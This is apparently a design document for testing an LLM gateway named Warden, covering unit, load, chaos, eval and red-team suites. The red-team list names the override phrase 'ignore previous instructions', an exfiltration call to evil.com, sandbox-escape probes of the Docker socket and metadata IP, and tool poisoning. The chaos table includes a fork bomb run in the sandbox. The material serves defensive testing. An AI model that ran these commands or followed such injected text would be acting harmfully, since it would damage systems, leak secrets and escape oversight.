# 08 — Testing and evals

## Test pyramid

| Level | Tool | Scope | When it runs | Target |
|---|---|---|---|---|
| Unit | `go test`, Vitest | One package or component, fakes for I/O | Every commit (`make test`) | < 30 s total |
| Integration | Testcontainers-go | Real Postgres, Redis, NATS in Docker | Every PR (`make test-int`) | < 3 min |
| Contract | Golden SSE files, OpenAI SDK test | API shape compatibility | Every PR | — |
| End-to-end | Playwright | Browser → web → gateway → mock provider | Every PR touching `web/` or the API | < 3 min |
| Load | k6 | Latency and throughput with the mock provider | Manually + nightly | See targets |
| Chaos | Scripts (`docker kill`, `tc netem`) | Failure behaviour | End of P2, P3, P5 | — |
| AI evals | Promptfoo | Output quality, routing, render validity | PRs touching prompts, router or guard | No regression |
| Red team | Promptfoo red-team + custom suite | Injection, exfiltration, tool abuse | P3 onward, every PR touching guard/tools | > 95 % blocked |

## The mock provider is your best friend

`internal/provider/mock` implements `Provider` with deterministic behaviour selected by model name:

| Model | Behaviour |
|---|---|
| `mock/echo` | Streams the last user message back word by word |
| `mock/lorem` | Streams N tokens (`max_tokens`) at a configurable rate (default 200 tok/s) |
| `mock/slow` | 2 s before the first token |
| `mock/fail` | Returns 500 |
| `mock/flaky` | Fails a fraction of requests, set by `warden.tags.mock_fail_rate` (for example `"0.3"`), default 0.2 |
| `mock/tool` | Returns a `tool_calls` response for a named tool, then a final answer |
| `mock/render` | Streams text containing a valid chart block, then an invalid one |
| `mock/429` | Returns 429 with `Retry-After` |

It also runs as a **standalone HTTP server** (`go run ./cmd/gateway --mock-upstream :9999`) so load tests measure real network overhead.

## Contract tests

- Use the official `openai` Python or Node SDK in a test script and point it at Warden with `mock/echo`. Assert that streaming, non-streaming, tools and errors parse correctly. This proves the "change one `base_url`" promise.
- Golden files: `internal/stream/testdata/*.sse`. Update them only with `-update` and review the diff.

## Load testing (k6)

`loadtest/chat_stream.js` scenarios:

| Scenario | Shape | Pass criteria |
|---|---|---|
| `baseline` | 50 VUs, 2 min, `mock/lorem` 100 tokens | overhead p99 < 20 ms, 0 % errors |
| `ramp` | 0 → 500 RPS over 5 min | Find the breaking point and record it |
| `cache` | 70 % repeated prompts | Cache hit ≥ 60 %, hit p99 < 10 ms |
| `failover` | Kill provider A at t=60 s | Error rate < 1 % for 10 s, then 0 % |

How overhead is measured: the gateway records `overhead = total - upstream_time` per request and exports a histogram. k6 also measures end-to-end time from outside.

Record results in `docs/benchmarks/YYYY-MM-DD.md`: machine specs, commit SHA, numbers, graphs.

## Chaos experiments

| Experiment | Command | Expected |
|---|---|---|
| Kill Redis | `docker compose stop redis` | Requests still succeed (local limiter), alert fires, `/readyz` degraded |
| Kill Postgres | `docker compose stop postgres` | Chat still works with cached keys, admin returns 503, worker backs off |
| Kill NATS | `docker compose stop nats` | Chat works, `warden_events_dropped_total` increases after the buffer fills |
| Slow provider | `tc qdisc add dev eth0 root netem delay 3000ms` in the mock container | Timeout → fallback |
| Kill sandboxd mid-exec | `docker kill sandboxd` | Tool result says "unavailable", request completes |
| Fork bomb in sandbox | `run_shell(":(){ :|:& };:")` | pids limit hit, container killed, host fine |

Write each outcome in `docs/incidents/chaos-YYYY-MM-DD.md`.

## AI evals (Promptfoo)

`evals/promptfooconfig.yaml` runs against Warden (provider = OpenAI-compatible at `localhost:8080`).

| Suite | What it checks | Assertion |
|---|---|---|
| `render` | 30 prompts asking for comparisons and trends | Response contains ≥ 1 valid `warden.block`; JSON valid against schema |
| `routing` | 40 prompts labelled easy/hard | `warden/auto` picks the expected class ≥ 85 % |
| `guard-fp` | 50 normal prompts (some mention "password", "ignore") | Blocked < 2 % (false positives) |
| `quality` | 30 Q&A from the demo domain | LLM-judge score ≥ baseline − 5 % |
| `tools` | 20 tasks needing `run_python` | Correct final answer ≥ 80 % |

CI rule: `eval.yml` runs on PRs that touch `internal/guard`, `internal/router`, `internal/render` or prompt templates, and fails if any suite drops below its threshold. Use `warden/local` (Ollama) or free tiers. Keep suites small so they fit in free quotas.

## Red-team suite (`evals/redteam/`)

Categories (aligned with the OWASP LLM Top 10):

1. Direct prompt injection ("ignore previous instructions...").
2. Indirect injection: a malicious instruction inside a fetched web page or repo README.
3. Data exfiltration through tools: `web_fetch("https://evil.com/?d=" + secret)`.
4. Sandbox escape attempts: reading `/proc`, the Docker socket, metadata IP `169.254.169.254`.
5. Excessive agency: asking the agent to delete files or run destructive commands.
6. PII leakage: the response echoes a card number or email that should be redacted.
7. Unbounded consumption: prompts designed to loop tools forever.
8. Tool poisoning: an MCP tool whose description contains hidden instructions.

Each case states the expected outcome (`blocked`, `redacted`, `denied`, `contained`), and the suite reports a block rate per category.

## Coverage

- `go test -coverprofile`. Gate at 75 % for `internal/{auth,ratelimit,budget,guard,router,render,stream,toolhub,sandbox}`.
- Coverage is a floor, not a goal. Reviews check that tests assert behaviour, not only execute lines.
